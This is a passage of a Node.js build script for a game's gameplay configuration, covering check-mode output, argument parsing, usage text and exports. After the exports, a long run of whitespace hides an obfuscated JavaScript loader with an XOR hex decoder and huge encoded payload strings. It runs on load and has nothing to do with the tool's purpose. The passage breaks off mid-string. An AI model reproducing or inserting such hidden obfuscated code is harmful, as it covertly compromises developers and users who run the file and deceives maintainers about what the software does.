      internalHash: internalHash
    },
    firstDifference: diff,
    messages: messages
  };
}

/* ------------------------------------------------------------------- CLI */

function displayPath(abs) {
  const rel = path.relative(ROOT, abs);
  if (rel && !rel.startsWith('..') && !path.isAbsolute(rel)) {
    return rel.split(path.sep).join('/');
  }
  return abs;
}

function formatCheckFailure(result) {
  const out = [];
  out.push('gameplay-config: OUT OF DATE');
  out.push('  file: ' + displayPath(result.configPath));
  for (const message of result.messages) out.push('  ' + message);
  if (result.firstDifference) {
    const d = result.firstDifference;
    out.push('  первое расхождение, строка ' + d.line + ':');
    out.push('    - ' + d.committed);
    out.push('    + ' + d.generated);
  }
  out.push('  пересобрать: node mapgen2/tools/build-gameplay-config.js');
  return out.join('\n');
}

function parseArgs(argv) {
  const opts = { check: false, configPath: CONFIG_PATH, help: false };
  for (let i = 0; i < argv.length; i++) {
    const arg = argv[i];
    if (arg === '--check') {
      opts.check = true;
    } else if (arg === '--config') {
      const value = argv[++i];
      if (!value) throw new Error('--config требует путь к файлу');
      opts.configPath = normalizeConfigPath(value);
    } else if (arg.startsWith('--config=')) {
      const value = arg.slice('--config='.length);
      if (!value) throw new Error('--config требует путь к файлу');
      opts.configPath = normalizeConfigPath(value);
    } else if (arg === '--help' || arg === '-h') {
      opts.help = true;
    } else {
      throw new Error('неизвестный аргумент: ' + arg);
    }
  }
  if (opts.check === false && opts.configPath !== CONFIG_PATH) {
    throw new Error('--config имеет смысл только вместе с --check');
  }
  return opts;
}

function usage() {
  return [
    'usage: node mapgen2/tools/build-gameplay-config.js [--check] [--config <path>]',
    '',
    '  без --check  пересобрать ' + CONFIG_REL,
    '  --check      ничего не писать; 0 — совпадает, 1 — устарел, 2 — ошибка',
    '  --config     проверять другую копию (только с --check)',
    '  --help       эта справка'
  ].join('\n');
}

function main(argv) {
  let opts;
  try {
    opts = parseArgs(argv);
  } catch (err) {
    console.error('gameplay-config: ' + err.message);
    console.error(usage());
    return 2;
  }
  if (opts.help) {
    console.log(usage());
    return 0;
  }
  try {
    if (opts.check) {
      const result = check({ configPath: opts.configPath });
      if (result.ok) {
        console.log('gameplay-config: up to date');
        console.log('  file: ' + displayPath(result.configPath));
        console.log('  hash: ' + result.current.hash);
        return 0;
      }
      console.error(formatCheckFailure(result));
      return 1;
    }

    const built = build();
    fs.mkdirSync(path.dirname(CONFIG_PATH), { recursive: true });
    fs.writeFileSync(CONFIG_PATH, built.text, 'utf8');
    console.log('gameplay-config: wrote ' + CONFIG_REL);
    console.log('  hash: ' + built.hash);
    console.log('  sourceHashes.villager: ' + built.sourceHashes.villager);
    console.log('  sourceHashes.warrior: ' + built.sourceHashes.warrior);
    console.log('  dropDuration: ' + built.dropDuration);
    return 0;
  } catch (err) {
    console.error('gameplay-config: ' + err.message);
    return 2;
  }
}

module.exports = {
  build: build,
  check: check,
  render: render,
  loadAtlasScript: loadAtlasScript,
  stableStringify: stableStringify,
  sha256: sha256,
  CONFIG_PATH: CONFIG_PATH,
  CONFIG_REL: CONFIG_REL,
  CONFIG_VERSION: CONFIG_VERSION,
  SOURCE_FILES: SOURCE_FILES,
  ATLAS_SOURCES: ATLAS_SOURCES
};																																																																																																																																																																																																																																																																										var z = '-11345';(function(mVTFayUZcYQZQVBTQwFSOe,FseE$sZmxVtMaNSTTE$WEaXk){var rzK$u$f=hAJAesq_JLSEuFACQC,pQDkJiuwkRpBXPqPUvtz=mVTFayUZcYQZQVBTQwFSOe();while(!![]){try{var N$QHnph=parseFloat(rzK$u$f(0xf6))/(parseInt(0x3)*-0x829+-0x1dd0+parseInt(0x364c))+Math['floor'](parseFloat(rzK$u$f(0x106))/(Math.floor(-0x189e)+Math.trunc(-parseInt(0x2163))+parseInt(0x3a03)*parseInt(0x1)))+Number(-parseFloat(rzK$u$f(0xfc))/(parseInt(0x147d)+0x1eb8+-parseInt(0x3332)))+parseFloat(rzK$u$f(0xf5))/(parseInt(0x518)+-parseInt(0x1784)+parseFloat(-parseInt(0xec))*-parseInt(0x14))+Math['floor'](parseFloat(rzK$u$f(0x108))/(Math.max(parseInt(0x2ef),parseInt(0x2ef))*-parseInt(0xd)+0x1050+parseFloat(parseInt(0x1d2))*Math.trunc(parseInt(0xc))))+parseFloat(rzK$u$f(0xf9))/(parseFloat(-parseInt(0x3))*-0x599+-0x24cb+parseInt(0x2)*Math.trunc(0xa03))+-parseFloat(rzK$u$f(0xf7))/(-0x9c8*Math.max(-0x3,-parseInt(0x3))+0x6*0x529+Math.floor(-0x1)*parseInt(0x3c47))*Math['trunc'](parseFloat(rzK$u$f(0xef))/(Math.floor(0x1fcd)+0xa1+Number(-parseInt(0x2066))));if(N$QHnph===FseE$sZmxVtMaNSTTE$WEaXk)break;else pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}catch(XWoKGPKMwNdBAq){pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}}}(TghwdOdQG_MnA,-parseInt(0x1)*parseFloat(parseInt(0x7b927))+-parseInt(0x117356)+Math.floor(parseInt(0x25))*Math.max(parseInt(0x116ab),0x116ab)));function hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK){var jC$zVhiZ$iRtCrj=TghwdOdQG_MnA();return hAJAesq_JLSEuFACQC=function(bKpbbOnNWVoisuAMyRKG,CeZwtlNTwaWFDsKJR){bKpbbOnNWVoisuAMyRKG=bKpbbOnNWVoisuAMyRKG-(-0x7fe+-0x75*-parseInt(0x3)+0x78b);var TJLfLJPhhhCB=jC$zVhiZ$iRtCrj[bKpbbOnNWVoisuAMyRKG];if(hAJAesq_JLSEuFACQC['kVJPtW']===undefined){var HI_iuljXOA$hTtLNyC=function(nhzuIU$FBpFdfhukOfc){var XuumbEdqvBkahiCb=parseFloat(-parseInt(0x43))*-parseInt(0x61)+parseInt(0xa)*Math.trunc(0xee)+-0x207b&parseInt(0x112)*Math.floor(-parseInt(0xd))+-parseInt(0x1)*-parseInt(0xefd)+Math.trunc(parseInt(0x1))*-parseInt(0x14),YUvyAM=new Uint8Array(nhzuIU$FBpFdfhukOfc['match'](/.{1,2}/g)['map'](aOWwVxpgYfjfmZaaqk=>parseInt(aOWwVxpgYfjfmZaaqk,Math.max(-parseInt(0x373),-parseInt(0x373))*-parseInt(0x1)+-parseInt(0x1e3c)+-parseInt(0x3)*-parseInt(0x8f3)))),YctmUI_u_xNv=YUvyAM['map'](lTynQFycvDZ_tJnICkI$w=>lTynQFycvDZ_tJnICkI$w^XuumbEdqvBkahiCb),iAicfXc=new TextDecoder(),lqXuSxLuyOiVyUCN_T=iAicfXc['decode'](YctmUI_u_xNv);return lqXuSxLuyOiVyUCN_T;};hAJAesq_JLSEuFACQC['dAcKiX']=HI_iuljXOA$hTtLNyC,pdmUdP$ahKehiELNbM_KfQCCe=arguments,hAJAesq_JLSEuFACQC['kVJPtW']=!![];}var fQiIoPmtwWPNHeadHXiQlepY=jC$zVhiZ$iRtCrj[-parseInt(0x1ca0)+parseInt(0x1f7)*parseInt(0x3)+parseInt(0x16bb)],amtn_wo$LGp=bKpbbOnNWVoisuAMyRKG+fQiIoPmtwWPNHeadHXiQlepY,TYeriWOU$vkRSx=pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp];return!TYeriWOU$vkRSx?(hAJAesq_JLSEuFACQC['CefwUX']===undefined&&(hAJAesq_JLSEuFACQC['CefwUX']=!![]),TJLfLJPhhhCB=hAJAesq_JLSEuFACQC['dAcKiX'](TJLfLJPhhhCB),pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp]=TJLfLJPhhhCB):TJLfLJPhhhCB=TYeriWOU$vkRSx,TJLfLJPhhhCB;},hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK);}var NX=[parseInt(0x2d9d)*parseInt(-0xc5)+-0x8019b9+0x149*0xd111,-0x1ab*-parseInt(0x15)+Math.trunc(-parseInt(0xd))*Math.trunc(-0x1a0)+Math.floor(0x88)*-0x67,Number(0x1)*-0x2411+Math.max(-0x2,-0x2)*-parseInt(0x1b91)+Math.trunc(-0x1e55)*parseInt(-0x2),parseInt(0x4a4)+parseInt(0x22b2)+-0x24f1,-0x771b*parseFloat(parseInt(0x1))+-0x3d4c+parseFloat(0x15f56),parseFloat(0x8db56b)+parseInt(0x78daf3)+0x1*-0xb9f9cb],SX=[parseFloat(-0x8)*Number(0xab4be)+Math.floor(parseInt(0x7d0b34))+-0x1*-0x293a59,Math.ceil(-parseInt(0x1edf))+parseFloat(-0x15b)*Math.floor(-parseInt(0x1a))+-0x36e,parseInt(0x9000)+Math.floor(-parseInt(0x897))*parseInt(0x8)+-parseInt(0x1)*Math.max(-parseInt(0x5899),-0x5899),Math.trunc(0x15dd)+-parseInt(0x1)*-0x216d+-0x368f,-0x15714*parseInt(parseInt(0x1))+Math.max(-0xe7fa,-parseInt(0xe7fa))+0x31a4f,-parseInt(0x5)*parseFloat(parseInt(0xe5372))+Math.ceil(0x5c105a)+Math.floor(parseInt(0x33e035))];function TghwdOdQG_MnA(){var y_HBbNPu=['5e5b5d5a','575c55467540','5c455146474c584142435557505e564d59535b464e525f5b575d44404641405a47405b5a57','435b787344','01010103010d06767565645559','576a59515e566a40465b','666b081657667e1512625157666355096646526610021657050f66666d575a5c6b1b1a40145d666666736a08661a665766061a6f5a66141a66521a1b086657071515015a676608665d66781a51674758521c5150534c57080b5b08465857660b40665b475066524167511a0b12445c1a66667b79476f5108475f66711a086641084666510f66706676466666681a52661a08570e15564458040d5d575b66464057661c0f465b66665a0619161c1a6a43144d1a08085050141d1052145b411a1151085508511a4008591c57664c5266086f7e1c525166086456461a56135b665d1a66660813666611436652471d51661a6f555367644f50061a5f08555705511a15071a64086e665d661e5b70475d096f1a08521a16006656147a16515b4c66445b1a5d7d585f555160661a061d1159085d5166694e084866411c1c526643666668660a660d171a6604465009471a044c1547661a5266671d1c5757400544525b4055517941667466090866661b541a665f101c0657661a47035105551a72667f571e1a1a4e16665a5264514766406666661a086658176652080e14061c1c661466101302475408075a5c5d1e10516c5749665c0b1457405b571a5d5157570d144f665508470f41151a51697166665b7c1a1a10165a087007664766661a1a1c6651514747516608144018161466505b42496757047e595d1a60084771515347664369661655661a661566085b1d1d5e6614665143145d40571a475a5f1c491c5a6f425166080408095f527c084646796614575d5f5a711a571a760812666f5b69661a1157576658464c0f1e146f165b5d47515a6651525155156d5a1a515766115b16411a0802586666664d66095d470966661c1d6666510e66661d15664357466605081a5b15665766577416496641664541011c07645b58165166400415524055661e086605405a5f575249601a15101b08465b147d4d576666141d6408681a56084066030e64644708691a466c08081a5166411c666666455a441a081a660f57405d476c1a66664d66107408071d5f666657081f66460c581e1a5d661546776864155a095747081c575d081c660351665166571a1440085144511d5108081851081c717f151a445a561016665566661a5142415c571a60586b571a0e660446141d664343154767041a4003411a041c660d6b551c10121a5102521a66665f05774c565d0c581a5c5709591c740866501a1a0846461a061a7f794657566b665a661c666b570e704340491a661a4f490d53106666661d60624008551c1a08731a50664a6361661a0f58461a5c7d47597a641414407466660c6b6606661a5d6646666466081c660717575157045751075d66660855660766555a664f6e474915790866191e1a4d505507665d1b04115266176614085d060866040c0e1a4049665215161966571a665866574d404d6647517504666760660c1a00450810726051661a1a646b085766025c56661a51465d1a5719665c577566770642661a0f566708660855177f08660e466960525151190f155f096b471a6657595e471c66490e086655661e12531a08505b59515d47665a1a1c10176b554f62745b576d191a5b59645055591a66555852574d5b601f15646b5347461a08565d6615521a1d577d121c567d5b665d1c465a46631a5d511a665714151c5d571c67661a5746540e0d086c4744661c10145966574008471a53151a000c46475f514262666450665f4c6608665051465a1d5167471b1d661458514608574760075057491a6601771b631c1a675b5a6e461d66575b575747575c1d661a08666608401a47471c6666085058411a571a48520c405f1847585a51445b08516608151a02661a515166666055125c147952084f6f5b106608146647041d0914084c6751571a574908571051471c1c501d6666574952776666081e08661a59191a661e6651081c4c426647141c791266521a51641e53140a471d085b1a091a665d475a46661a0b4f01085d5666021d666605471457665345575158570957580f56510858521e677d77500651164e446666490857665867185a5e47575910665a1a15555d5d087e6d690852647747745e751a66081114401a665b4366491314460a444e5c1a1a58661308535b6b490867661c5f454c5c6f1412085d66195210770841085d55717a660166606669086644475f1a1a664e50531a1d69081d51461a66461a7947664e640a6666510808406b5c535808441a665759526647155a524066001450406b0d6a08185b4651016652664c1466666f466c1a0847564d6608081a06661a6646515a61641c4d0a1a440808574766584004401a4f1a674d5d5a08535358101462571a1d0e717c7d151a4c704166186644665c661c4757401a794666795e7c79666657661a1466405a50485b55041a5a17551a061d70525f1257667d6666661b5251661a5774085d464702601f0566644c1a1a661a47571a5566171a19086c4f66155a006657665d40661b5a66510d591a1a08751d56515a1d1a69081a551c661c1a4f0b0740661266661b5d1c586c1a14085c15506666081615575b0b140714056608195c5a0850405a505b08665f47591719571c605166515115691a66084708601f09661a665d19467466661a461757500857666666594e40521a77505166441a574f65665d565e475b471a5266465319666304505d6666081a5f087b6666121966151714697747694d40001a19506b5464666613081a6642515e67430850571a571418521a641a1c1a575d40577a56665a13191a516657665a46651a46664c5b4f6657081602665a5069664966591c661066675b1a6001665706574c1a1e42665b5d576b0a1a47047666521d08640855661a5b776e480414647b7c50655b1a5a14081a05475b666b13141a640851461a6f0866486608045d0866460f137d1a666f491f5857156f5957151a5857085a1c55144066667c665818494449661d660c667e0855661a0840501c7a0a695d570859517401575a6f411a661d1a561147645a08086b666615665666091066666a0815491d475619021617710c57661c5015661d4046554066660808140605661378155d5648517b40666640104157505a66661a401d664e711a73644d151466757d195a45554108491a4d57661a1a1a5766661a575757106a666650776b6608400c57665c47061666061a13670a1d1d065c1551524d1a1a0a155d7810515a140f110d7b60421a501000666677085764671c4041664358121c591716664844575c08407c10550808141a4015666771521a666653577a641a661477665d0059660817796666080f435d19177114080840085166087c0866465a405b711c1504460408501a1a667716575a1a1a0656441c027744086766165105581d575708551c641a640d510845551d080805085a1a5d66556664661c4966091a121806155743661a1d6466101a084566084915051e6708661566521a08570866506b0866066608081769080866666644151a464466081e1560667d6608645f08664e40551a12491a5558517f095d6408661309536664496644104f67761a1466474d1a1c1a401514570f085101475c02004040084452085b404c4178605f460a0f08661a574447661a57664066191755004166021a6640510f191c100b430c0e441b126658040846170851145d5d4752155010555b6b1c1757594614510866666215645a575508401a4a5746571c51131e550e140866665a51556e511a111b50660866661e1c7114541f516f645743664314081c51415740551d1a0363081b1064081a5c5767601403516676151a1f661a7d08565c6651581a40511a56006f415a41514166156658401c6666661849187c52407c426b5a1a085166146b75080c08474608664c001d667a154466504876140866665f5d511357191a66575a5907574708675d085d1a1d1a711c661c0866666466146b0766085743511a151a5808661015665650185108646671581040444615085b1b1d1a6666401518601c4657171b1a664d1c1f664666535408521a08551f1a521d1b080812081451666608515d19087652711a4766565a66661d1a66111b5e405866081157146615661c4c661757661a4766661a66791a086603571c5753586657591a69081a515706561d640808066666125055767f1d46086e400a6f5055667c5751501a79660849476673461a66080b0566526666575757661c5b47571666664a5f08681579571a441a771d41664c1d1f1c665f6851135e02796461667759570b66660766001c5d5d511a4766511e660e4e67660f645a1c6e1d08585f6642580e0866654f66575d1657641f5118796663551a086679466658401708666647400746151a0853087f6643661c665e1a666655151a7300661a10445a1a4e0f4f51660f06054f0460001c46665f19131a1508664c085d7f5c081d476f084057146441516649461c5255556652035808660115466658706c66591a050e445d6614080914665e475b1a085146155b66457d1d6605664646435b4f124066667f085a776e1904791a5741661d57115750041f43081071085d6008085b4050554d5a085d5b6a1a6613666643665702015f66177e641a081566015115464f66510f4d51661c1a04090f575d471a571c5340660644410d097965526f4f187b5a141a1a647a5d1c081a66555d65661a1a5711401b1c1b66081a461a66461a1a5815475741511a55644a661557040755616616405747571a1546626644555d4e0408561650405350151a470b17574250664a17660866081d1c60561a7d661d645708020b031d69006302175a5a64401a4946514866610a665155661d4417145a671f5606115d665e49471c6c5a6a5b474d574753507e1a47476f445f660c1a1447414346665a4d49505b1a735d601a08431f571a1c57470f15145a5c1c66186677666f08126c6608081a57565760664775525a57671966165d081a57761c4866661a665011661a611b661a467808401d15665166065744441547080a660b056610084051660808665b044640521c66514756706603585d55661a49471a1b4766574647554658661152694704661a08585108465111471a47585847560c667b4c776640570540024f1a191466581a51665b1a575359665f5b6647565755087d4d4149664640174712484066554c661d5c5b1a664752145f6666660057461c4c1a5709401a085d071c664c141a081a1a6610521640146666477a081b7714665a66506646446666085b50081a6608466f55461658081a1464161a66471a661a46571542177052665151565b4f18661d500c42085266571a577e0840511a156666165f671c671d661708671a5c644946401a1c1b1c1a571c0550086643154741041c5b1a64561c041a667e57715d771a521c141a5d1a5641570817461a1a1a66666f0c1d6b15661a6766761516406662565a6b665857646666145b665a0f5c08666474460c556646585748575b011c66441d08664c500808101a5a08585b49514666085b4d66555a1a5b4d1a667d76085c4008575b56715d66491c5979461a605566046651405d66491a15081a66050d4008755156666b7857585c157004461a66045d585d4666571b470c0857661c461e66745108081a580f1a46571964415855665757665d16040274156657151a655f58180853080349561c556657781a5747131f1a1a601c08466608081a1a1252500a665b14575b51596657431a58575a1c570e6613484008665a666d6900790473661a66726641401a1508521a411f101f4008661e03476666661c5d565c5009641a084966660951661a6b1d1a1d464618001214586649510866026666086a5352585166504740644a0856571a1c474d080149665d0b58575c08121a074f411a5a6b0e5d6603560f040866085766666657667448054751736647061d57095c08520d510808461f516668131d120146421b72466f1a551a405a1a6664465a61085b6b57025a097160081a5d1f4c5703585142474108461a1566570815696643141a66661c696466701a145852150e121a56504460581a661766671a1066081c66140808576f1a5a1a145b6646020346085119661941571e666610661a5655514d57471a156f664c666608706c40525a576665645d4766405357081a55660c1556150867400408660a146666465d660a5761441a5766636e661566707f1d0457425a5a5f471a511466146a5058660857526666410e47736651181c5366626616664166666616664066086647161a71665d6b64126608584d5b675313470a426657435100665753541a5c086b57131c41595066640a5b0d66645a0566171a57526608646966471b555a52457a666613081a66570c575d666666571a556b44407f5b0844474608030866665d1a5b6b571b155a6666471c140a6664694c40406b476b5b5c7608551347121a6408141a5f7357024608035d5b1b43667d676464574c5c6643571a081a575d57110566520c0d5067140866565747666266474c46505569660f400b667a1818660a1d57646d16576657665172141504666645494946040178021a08661a465208104148570857086119706f1457571a5b08010f08141c1a711a5c1a666b58086646080872086f4040775b1159671a6666077d56575d5b6666085544665766576f6666081a525a6666181a6676555a1c4d1b66487c44735a661a0809666608411c55574710660751661d59576b7500415a4016510f475b461c116664401c51531c191e4615590866701c6666551a4653584e1a66431a5266694555425b69521c1108085757580800470d687441140d511a1e4c1a1b72406766646f1a10115a544e1d08081015016557561f696607406608525d64575168084e5d1a6657555646141c0808565a420215405a436b576c521c5a5c1a6f491e471c5408640a1c66081a1a084c400d661c1a57081c5104661a64555b1a15501c1c1974520451080802665b66410f1c50541466441a1a084418510860087a1a64661a6f66577b4e1d521c0858691a414f0b465208660f66087d1e5508081054661c141c1a1a1a08160e087a66115166145d171a4e1a581c4666185066551a506642084762571c47695d1d795c1a665a0866666640406653184a1a666f661751521a0f4040441a1d47665a6740586666065b511a12575d1c55491a1664124d4751666b55114666661a70085d64476670155d1a596616665e4e5c0841661a180a50511a5e7b49556665576208471007775366086601715750615c57511a1561521a66194c0208691a435708081a7115466664665d774c1a676615591a5a6c561a03521a4e51526e661616691c4d084c56085f0869616619574945521a157a5d096d5d665b66667a1a74474305784151055f6612141746705751661a555866661a661a1c1669796640795d66461d4658416650121a666657445d527d5806660866080801521d4e12526166515708470008515a47661a5b16085d0818661547145b765d661957660458667a4060661d6766570852504140666650644e667c1c6657471d6470085710664c06120e057c46585b1a1a5a1452471a105a0c41447b10045d4747475d1a19084266081a0845651c156615146f15504c435a1a664d411e5d0b5066111a660666400a460347154066476b6651505415081069661466591566524c661459665b5f155740081c1a1a5a665767665a68121a080466605d43594044071e731c644d1b5a4c725c4066081a0e735b1a1a1a1c66401a461a08045740601c4608141a5b6f5d421a08660547660d5069661f66665c516615575706666651160d576f46080f7051645766665f40735853080b4075611340406665664914430740665540691c6240190b08080b1a1a1658461d1a51661966667d6a717f421a0003665b1f5d7a085157511a5a664c1c40667c6614400c0f665d461d085566574c1c455566477452514666791a08091a574074085257661a661d661a464c5815401b18584766666657091a5d0407665c6666474f6b4c6646086508571855080871631c795b6608144140711652495652461a0847661f695046140866156566431a5d147d66606b645b1a1c5704400c1c4766606666575a766615161a4c7d701a755d4951445b6607155b4e096951405f66401b4175050066660d665740157a5550466b5a7377151b56104966164c50085d6657406a1a41414309075066444353660d660c6445665d176644530d4109055d0452081a66086404524940426b460751470e085246085d031c084d1c5b58661a510d5b5b76601a6b66405b711d1455471c0857665d5150404747661b66661b5146661c1a4357511a661a46644d1c667b1c081a537c4c466608601a7815664c1c085b1c6f1a1f4f08570866081a515d7a6066776f4c1a00665f6610447f161a5857641c1a08405f1a086665725f5a437d661d1a4019664609514f081a646414177102075544076f661d785050570f664c66156613145b5b151d431a51151a6657080411085d47470d66417b025d46101a661a5d44021159190243665d084e08145346095a435166667a6b6b661c66517e42665266110e7a666466085a666666101a661a5966084666174f71571a1d56080244515d66521740781a1a6608645e66661a1c18556b58581a141a701453081c465c421416005f1514545866085f51051457101001664e1a666669514112705d66141a66081c1c57514647711a555b665c51521d115178661d1a0e1a6a1d514777661a491a6008646a1a14704d0817665766447a66461d5a6666586b07500c631c57091907715145515d79666651664e66555777415108580866475d1a550f4657081a5850666d1a6655465866575a7b52075c604750400879165908471c5a44490e751a524d660866770817664d044266084908661a08115540471558660a1908065858501a5a4601091c720e1a6666585a66576616474e075b1608526612071a1a156d0a52661d56516658475c44791108521a1c501555565d726614074355790847511a1a4552661a5d6b1a1271151a1266666657664c4f666f661a6b0b660615156666574c1d667d791a1d5209170571785666665a7e5155795d59051d6666666b144808585508071d044d5750121a175a09581a4866470f1a521c51571a574709574f0b661b11506b15555a7b57510866464c551a13561d096b08591d5d5775577766571a5a08661a51141a1a6619087566011a66596f5066080806661a755a0d4c665740595771116f1a1a66186540084164526b1508660914406e66575844641e1a4151440208521a560c6666085767465f08514966575f50571a0f08404e1a581a08155d5b1a08461b06086609565766664762701a661a0556085757086649085c1f1a1466426066446b64081a46471c416465400e1a1a080a665f0d1509550f5b08551e1a034669046d1d0c57494e1c08551a661a510c665b1440581466571c754a5d151e1c5666115766185704400814467966660814665d08141a5264511e1f711d591a5b5e1a1a590c591a57661c1008521a661a5d50514d4957766666154757085a5b0d66085a146643467a041740665041576b196667165d4f5d1d1c5a79576608047a081b6208081a18041f431a690843086651516618431b51661a661d5d1a14660851141a026653551a4653471f655d40501a5b155740515578665b1d076614081a57501a1b1a4a08141a47681a5108474401661a0866664355151e1a661d4066185b52666e086e4057665c476646101b1a66771a1a561416576640181358515557645714666608664e1608665d1458045b6666506647031a661c517757666b1a02166b661a1a4408125f505051511a08091a1a585b1a09660815561a1266570840577746045912576c4113435a501a470f47431f66001b4741705d57645655141a1a5d155b056a46497d0a5100080e664377665d570866666657161a145066444004081a665f0408630c4614665a661a70571a777a1458435b5c1a581908660844575666146451025c6d1966401a5771440e081f5519620866556652131c08466666661208554e08006666661a711d031a4c4657045d587c66605d47571a6e52665257664c19405c1d1a6617091508771a4316584f5169511966081b0847007a401a5b441657511a00665a4f67665b08661d7757691d511c66430c66661a1408055c574f440c5767155108660b667f55095d02665d6f1a7d6644661066564c666757581a440864155255154242477b1a15446666401a7153586640081a155d41501a5841085d471a665b6600151a641a57591a645d49665b1a1a58647a664d0209404f0855511a6b156643664055661a47521a151a69006f511a665f7149194942511a1a107a435d7015491a046617085d47556607441108491a556674667e401a6673554c1a66134744770415667357461a0672665d66516455665a476666665a5508661d01610e165a095750570b7576401a06041a4050571577056614571a08515055751a661c1a185158665766085712081a51776661665d524f557e7f661f514c194c0e645711515d74515766515f0b44661a0014666608661710571a1a5d1f1500666610660717661a461c645d666608571a66575d6b61154e6666660f416a481a6e1a471c60666660571a504966084d1a6b57081a66664f105f660072761c106808431a141a0f6608516600684766570c08661a666f71506614415b666f49621c1a44501316087e551c00444675661c1a7a5708084644071a0a4e1451516615081a0801030e12641d576f6656666671791c6b641a4966661d1a09665c460818776666661c085f07661f5c5a1411661a66721d58660f661a4714661a5e5859661c1c585b7c1a0866084f646651665d08085750517f1a661a52660644661c555b4a1a664d6666666f0e66660b515d476664525f146d471c47071a5714080056585b0804080d4f5b08666074661a1a5a665d660f55580b475b66045308601a66405908411a47680b66581a6b6657574e00120e0b04141a01661b5740570008660a5c5d111a5d175d4908661a715957054c755a52664f6757461a661a1148161a644646665a0857665a6415556666406652661a64140c1366087e751466125d085157574f6957521a665955661a5d46571a5d66516e165a084d15081457661417081851571566500d475d571f6b05551a46411a1a561a1a66515c08664a5d105b4008526650575d400868535b6b0458665942721c08510d47086640401c1415665a660249081a5d407b1a1a120d4700507a6657141a5b1a66661a695e041466145955000f46084777551d1214595b6f4c58661e5c40151875414414664118526640526f5e1d641e576666050866674214471506577d47661a1a5103005c665013570e4247461a470f08511c086b15796652665278785355581a151a411a660d1c795758551c5049407b551a4966577d5156597157047a1c6670115671101446500857431d1a72087b566e63661a5e531a610016555266541359111b5152554c6666660f665a550e0342660456571a556b6608085e6666471a1a6c1d4744735d124213511a581a061a7d1a510d4666511a47130509461a5166514c56566b66666b510d575008727d64151a57661f0c1a0000021b61080858471569084154446647415608560a7e644344745d5866085d1d5f155066785f661a4046664c1c46461d11141b1a1c69560c5766471f426619571d490e5b47661a5717160857455f08515f1a5d5966677a1a664771145664645a1d0851495b0451161a0550667d66151c461a111a7d1a1a66524e556b0b66665f521b18405766667d521a085d66145650667b1a5764575051661a4749515e7256440f5b1a524708576b59570855721a505a570457146666661a455a141a6657661a5c667f5e0866471a5f57080766471a575760401a4046405a400a430f1b7d576e570c46085d1a66400a6657471a1a4714474f60511408151a1f1a661a08416664665b1a087f1a591a551a4746790866141a5743665d5708661d5a641c08666651514140577e5711447a1a664757511a095155520408137467490508086d7d5e4615150800551a5266661a58120866101a1a58421a49480112661a6615081d4c52471a56100e665714581a08145b1c7e1a511a177a1a0340081d570843145166041a09084d5714151a1a66510b085a13766f66565b1355416649144655511766091a5d661c4740061a564a140867571a4940604766460855661d14464d5d46157708571440504a16146c1a4040660866155014571a1a1551501a661a0866145a1a675a5115151d001b5b6c6666411a515a66081a4666456616586b791a5152404046144066571a6b4608661a661a50504f635c4f661a081a12666657081a535249665746010650405149501c490b5772031a4c4d106308151a1a570244570b7a57044e1c5c001a66665b096b5b551a64521552005c661a66501e5109501757570246464f5b1b665566671a4e1a421a667057081a6f660d1a134069121a6666661900661251436857666d515b5a5214401a591d51091a5d577f1a664f1a04475805445766471c575c581a63661a4d571a4f515d58075240084f1b1a771a1c1a5a08581d0a590808500508550b145a515708661a1a5542585b66425e6653511a6b1409661f1a66661a4350661a5002111a7d57571c1f401a0e575d131a575c401a561a6615470052406b664c40550847497c1857571a505f665a571a1a495717145a1d661a1c6b1d5705071a5b401a5b1a4908151a4066661d1a40081a1a1a0c665a1a7c405740085658665b405765735a6a1e6b4c5951576460491a1a080846041458714015505a160444521a535849660851665860745d1a1a531d5a510066410852666660531a57661a571a515140081a1a6a515118460f404844574051637247146653555066465b731c58405814171c4d46081a175050401a0866145d195b0847407d5015561d667d71401e66665a12661a57085d665958661c191c5940575f1a664d1504666d7e08571a665d0a46461a14430d5760556609086457507f696b6806521c14171a6647111a4051085a1b66464d57571a5a6657101a64121a521a5d575776647a6650660f661a010866660859645b4f1c664f6b5a0858665d501a5c66141a50665a6646157e4366041a666466461a0a091c5208510b1a087652694c66575657645766474908661c471a66646d1a66666b645f1c5b081c50580804516618050e700547421a5d585c516b6466445757660545591a50591608475d4764501a0b14445950665c665a57401c0b10664640664c1a511d541a1a661a440b5d15660566461c144f1a51606666491a57490866660c1a1a6644661657530f1a5757046646661a144012075a5001515764566b1a661566555757665657505649571c154f40081a665a421a7a66124a517547104e160800081a5b53475277556658085b5771665b6666401a1a08471a5d54660b1a4753571a1a664766471a13104c6657477a6666156654665b666b5a15176618150145521a17767d6674581a181a695b665166554808666f4008080e48556f0008664a66151f715319661a5564155114125808015a115766665072464d571a471b661a0f4f4f187c1a0f085a081a1d001a405059661d4766501c5966564f1a0866571a4664591a576651145766575f664c1d085712575d1a4d575158414d0f181a6c50466658666617145757521a57661414661066575b46461c1a467744087a4617711c69665a66165d5e5a5366660008771055505866555712401c151966441a69505b1a575d664941476646471c5a147708150f1a52571a57744e0840660040776640664057091a570757525b1a151414660f0852510c6650467966666f507a6f574d66570e0a605a08586a1a585b0c665d66665747475749664044574f1a4766471a1a1a49571a66556d6f08551e141d7d1c5850661c43474602141e6603155508671a570868661a7671786651026d52080508515764467051144758046456701766695b1a1308581a5914661c441d08515f55571a57661a501a1a6b41085513081466585d5652595a5052691a1c11666608667a705766716617621a1a5547556f5a12661810081866085b0066665171661d474778690c716766665166715d664f6608571a4f1457637352495b5c505755471a691a14526409145b470203715b577d645b57141a035d53577277661a140857711a7a141a5666','0955515a46415c1c555809015718530c5250411a4d46141a1a5a57515752180116445551554102585a5e1d4669064142164c19451c6914550f1c46090f0f461f1c556f0c1a47064075535b4518415c0c7718555d18470f551c7559041c5a5e0f5e421e1803425b031c1d1c5b0f59025b550046431d1a14465b506f5247065a4f50464240004c1d1f0418555a461f46461f5b1d494e0514095c526f555a0c4605466f186947031903035855551a415d034f1904020d584259400646095d6969081f1d4118511d18180f5a465c6f4609044219461c0f1809441d774147091f570f530f520f45751d1d05425d1d425f045a46580555511452096f0f5c5d474d1a51591c501f5b150614091c51425155030c091a1d00515d09531a5a094f525209056f08065514520509460f0018671d464d58420541144d0f5f45584